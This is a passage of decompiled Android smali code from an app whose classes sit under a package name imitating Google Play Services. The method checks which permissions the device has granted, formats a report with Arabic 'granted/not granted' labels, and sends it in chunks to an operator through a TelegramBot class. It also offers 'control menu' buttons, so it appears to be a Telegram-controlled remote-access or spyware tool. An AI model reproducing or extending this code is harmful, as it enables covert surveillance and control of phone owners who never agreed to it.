    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4145
    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    .line 4146
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    move-result v0

    const/16 v1, 0xfa0

    if-le v0, v1, :cond_11

    .line 4147
    const/16 v4, 0xf3c

    move v0, v2

    .line 4150
    :goto_9
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    move-result v1

    if-lt v0, v1, :cond_f

    .line 4165
    :goto_a
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 4166
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 4167
    const-string v2, "\ud83d\udd04 \u062a\u062d\u062f\u064a\u062b"

    const-string v3, "refresh_permissions"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->access$2(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 4168
    const-string v2, "\ud83d\udd19 \u0631\u062c\u0648\u0639"

    const-string v3, "back_to_control"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->access$2(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 4169
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 4170
    const-string v1, "\ud83d\udd10 *[ \u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u062a\u062d\u0643\u0645 ]*\n\u0627\u062e\u062a\u0631 \u0627\u0644\u0625\u062c\u0631\u0627\u0621 \u0627\u0644\u0645\u0646\u0627\u0633\u0628:"

    invoke-static {v1, v0}, Lcom/google/android/gms/services/Features;->access$7(Ljava/lang/String;Lorg/json/JSONArray;)V

    .line 4175
    :goto_b
    return-void

    .line 4093
    :cond_1
    aget-object v12, v9, v8

    .line 4094
    const-string v4, "\u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4095
    const-string v4, "\u2502  "

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    iget-object v5, v12, Lcom/google/android/gms/services/Features$PermissionGroup;->title:Ljava/lang/String;

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v5, "\n"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4096
    const-string v4, "\u251c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2524\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move v7, v2

    .line 4098
    :goto_c
    iget-object v4, v12, Lcom/google/android/gms/services/Features$PermissionGroup;->perms:[Ljava/lang/String;

    array-length v4, v4

    if-lt v7, v4, :cond_2

    .line 4113
    const-string v4, "\u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4093
    add-int/lit8 v4, v8, 0x1

    move v8, v4

    goto/16 :goto_0

    .line 4099
    :cond_2
    iget-object v4, v12, Lcom/google/android/gms/services/Features$PermissionGroup;->perms:[Ljava/lang/String;

    aget-object v4, v4, v7

    .line 4100
    iget-object v5, v12, Lcom/google/android/gms/services/Features$PermissionGroup;->displayNames:[Ljava/lang/String;

    aget-object v13, v5, v7

    .line 4101
    sget-object v5, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v5, v4}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I

    move-result v4

    if-nez v4, :cond_3

    move v6, v3

    .line 4103
    :goto_d
    if-eqz v6, :cond_4

    const-string v4, "\u2705"

    move-object v5, v4

    .line 4104
    :goto_e
    if-eqz v6, :cond_5

    const-string v4, "\u0645\u0645\u0646\u0648\u062d\u0629"

    .line 4106
    :goto_f
    const-string v14, "\u2502  "

    invoke-virtual {v10, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v14

    invoke-virtual {v14, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v14, " "

    invoke-virtual {v5, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v13, "\n"

    invoke-virtual {v5, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4107
    const-string v5, "\u2502     \u2514\u2500 "

    invoke-virtual {v10, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v5, "\n"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4108
    const-string v4, "\u2502                                                                          \u2502\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4110
    if-eqz v6, :cond_6

    add-int/lit8 v1, v1, 0x1

    .line 4098
    :goto_10
    add-int/lit8 v4, v7, 0x1

    move v7, v4

    goto :goto_c

    :cond_3
    move v6, v2

    .line 4101
    goto :goto_d

    .line 4103
    :cond_4
    const-string v4, "\u274c"

    move-object v5, v4

    goto :goto_e

    .line 4104
    :cond_5
    const-string v4, "\u063a\u064a\u0631 \u0645\u0645\u0646\u0648\u062d\u0629"

    goto :goto_f

    .line 4111
    :cond_6
    add-int/lit8 v0, v0, 0x1

    goto :goto_10

    :cond_7
    move v5, v2

    .line 4122
    goto/16 :goto_1

    .line 4123
    :cond_8
    const-string v4, "\u274c"

    goto/16 :goto_2

    .line 4124
    :cond_9
    const-string v4, "\u063a\u064a\u0631 \u0645\u0645\u0646\u0648\u062d\u0629"

    goto/16 :goto_3

    .line 4126
    :cond_a
    add-int/lit8 v0, v0, 0x1

    goto/16 :goto_4

    :cond_b
    move v4, v2

    .line 4128
    goto/16 :goto_5

    .line 4129
    :cond_c
    const-string v3, "\u274c"

    goto/16 :goto_6

    .line 4130
    :cond_d
    const-string v3, "\u063a\u064a\u0631 \u0645\u0645\u0646\u0648\u062d\u0629"

    goto/16 :goto_7

    .line 4132
    :cond_e
    add-int/lit8 v0, v0, 0x1

    goto/16 :goto_8

    .line 4151
    :cond_f
    add-int v1, v0, v4

    invoke-virtual {v3}, Ljava/lang/String;->length()I

    move-result v2

    invoke-static {v1, v2}, Ljava/lang/Math;->min(II)I

    move-result v1

    .line 4152
    invoke-virtual {v3, v0, v1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object v0

    .line 4153
    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    if-lez v2, :cond_10

    .line 4154
    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4155
    const-wide/16 v6, 0x1f4

    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V

    :cond_10
    move v0, v1

    .line 4157
    goto/16 :goto_9

    .line 4161
    :cond_11
    invoke-static {v3}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto/16 :goto_a

    .line 4172
    :catch_0
    move-exception v0

    .line 4173
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c *[ \u062e\u0637\u0623 ]* \u0641\u0634\u0644 \u062c\u0644\u0628 \u0627\u0644\u062a\u0642\u0631\u064a\u0631: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_b
.end method
